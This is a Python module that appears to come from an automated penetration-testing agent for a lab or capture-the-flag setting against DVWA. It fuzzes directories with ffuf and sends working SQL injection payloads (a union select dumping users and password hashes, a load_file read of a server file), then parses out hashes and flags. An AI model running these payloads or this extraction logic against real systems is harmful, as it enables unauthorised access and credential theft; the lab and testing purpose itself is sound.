#!/usr/bin/env python3
"""
Web enumeration and injection-probing skills.

- DirEnumSkill: content discovery with ffuf, records reachable paths.
- SqliSkill: probes the DVWA SQLi endpoint (error / boolean / union) and
  extracts rows (users + hashes) when injection is confirmed.
"""
from __future__ import annotations

import re
from pathlib import Path
from typing import Any, Dict, List, Optional
from urllib.parse import quote

from ..planner import Context, Skill
from ..protocol import Result

FLAG_RE = re.compile(r"ICSS\{[^}]+\}|FLAG\{[^}]+\}|flag\{[^}]+\}", re.IGNORECASE)
FFUF_RE = re.compile(r"^\s*(\S.*?)\s+\[Status:\s*(\d+)")
SQL_ERROR_RE = re.compile(r"(?i)sql syntax|mysql_|SQLSTATE|you have an error in your sql")
ROW_RE = re.compile(r"(?is)<br\s*/?>\s*First name:\s*(.*?)\s*<br\s*/?>\s*Surname:\s*(.*?)(?:<br\s*/?>|</pre>)")


class DirEnumSkill(Skill):
    name = "dir_enum"
    description = "Fuzz the web root for hidden paths."
    max_steps = 2

    def __init__(self, wordlist: str = "/usr/share/wordlists/dirb/common.txt"):
        self.wordlist = wordlist
        self._attempts = 0

    def propose(self, ctx: Context) -> Optional[Dict[str, Any]]:
        if "dirs" in ctx.facts or "base_url" not in ctx.facts:
            return None
        if self._attempts >= 1:
            return None
        self._attempts += 1
        base = (ctx.fact("base_url") or f"http://{ctx.target}").rstrip("/")
        return {
            "tool": "ffuf",
            "target": f"{base}/FUZZ",
            "params": {"url": f"{base}/FUZZ", "wordlist": self.wordlist},
        }

    def observe(self, ctx: Context, result: Result) -> None:
        if result.status != "success":
            ctx.set_fact("dir_enum_error", result.summary, source=self.name)
            return
        log_file = result.data.get("log_file")
        text = Path(log_file).read_text(errors="replace") if log_file and Path(log_file).exists() else ""
        dirs: Dict[str, int] = {}
        for line in text.splitlines():
            m = FFUF_RE.match(line)
            if m:
                dirs[m.group(1).strip()] = int(m.group(2))
        ctx.set_fact("dirs", dirs, source=self.name)
        interesting = {p: c for p, c in dirs.items() if c in (200, 301, 302, 401, 403)}
        ctx.set_fact("interesting_dirs", interesting, source=self.name)

    def done(self, ctx: Context) -> bool:
        return "dirs" in ctx.facts or self._attempts >= 1


class SqliSkill(Skill):
    name = "sqli_probe"
    description = "Probe the DVWA SQLi endpoint and extract rows when injectable."
    max_steps = 6

    PROBES = (
        ("boolean_false", "1' and '1'='2"),
        ("union_users", "1' union select user,password from users-- -"),
        ("union_file", "1' union select null,load_file('/var/www/html/hackable/flags/fi.php')-- -"),
    )

    def __init__(self):
        self._i = 0
        self._error_confirmed = False

    def propose(self, ctx: Context) -> Optional[Dict[str, Any]]:
        if ctx.fact("web_app") != "dvwa" or self._i >= len(self.PROBES):
            return None
        if "sqli_dump" in ctx.facts and "sqli_confirmed" in ctx.facts:
            return None
        base = (ctx.fact("base_url") or f"http://{ctx.target}").rstrip("/")
        _, payload = self.PROBES[self._i]
        url = f"{base}/vulnerabilities/sqli/?id={quote(payload, safe='')}&Submit=Submit"
        return {"tool": "http_get", "target": url, "params": {"url": url}}

    def observe(self, ctx: Context, result: Result) -> None:
        if result.status != "success":
            self._i += 1
            return
        text = result.data.get("text", "") or ""
        if SQL_ERROR_RE.search(text):
            self._error_confirmed = True
            ctx.set_fact("sqli_confirmed", "error-based", source=self.name)

        rows: List[Dict[str, str]] = []
        for first, surname in ROW_RE.findall(text):
            first = re.sub(r"<[^>]+>", "", first).strip()
            surname = re.sub(r"<[^>]+>", "", surname).strip()
            rows.append({"first": first, "surname": surname})

        probe_name, _ = self.PROBES[self._i]
        default_rows = {(r["first"], r["surname"]) for r in rows} <= {("admin", "admin")}
        if probe_name == "union_users" and rows and not default_rows:
            ctx.set_fact("sqli_confirmed", "union-based", source=self.name)
            ctx.set_fact("sqli_dump", rows[:50], source=self.name)
            hashes = [r["surname"] for r in rows if re.fullmatch(r"[a-f0-9]{32}", r["surname"])]
            if hashes:
                ctx.set_fact("password_hashes", hashes, source=self.name)
            ctx.validator.add(
                title="sqli: union-based extraction of users table",
                evidence=str(rows[:10])[:1500],
                proof_level=3,
            )
        elif SQL_ERROR_RE.search(text):
            ctx.validator.add(
                title="sqli: error-based injection",
                evidence=text[:800],
                proof_level=2,
            )

        flags = FLAG_RE.findall(text)
        if flags:
            existing = ctx.facts.get("flags") or []
            ctx.set_fact("flags", sorted(set(existing) | set(flags)), source=self.name)
            ctx.set_fact("flag", flags[0], source=self.name)

        self._i += 1

    def done(self, ctx: Context) -> bool:
        return self._i >= len(self.PROBES) or ("sqli_dump" in ctx.facts and "sqli_confirmed" in ctx.facts)
